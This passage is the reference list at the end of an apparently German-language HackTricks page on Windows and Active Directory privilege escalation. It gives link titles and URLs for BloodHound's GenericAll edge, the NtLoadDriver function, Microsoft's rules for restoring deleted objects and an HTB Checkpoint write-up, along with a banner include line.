- [16] [BloodHound – Informationen zum Missbrauch der GenericAll-Kante](https://bloodhound.specterops.io/resources/edges/generic-all)
- [17] [Undocumented NT Internals – Funktion NtLoadDriver (Internet Archive)](https://web.archive.org/web/20200313000124/http://undocumented.ntinternals.net/index.html?page=UserMode%2FUndocumented%20Functions%2FExecutable%20Images%2FNtLoadDriver.html)
- [18] [MS-ADTS - Autorisierungsregeln für die Wiederherstellung gelöschter Objekte](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004)
- [19] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)

{{#include ../../banners/hacktricks-training.md}}
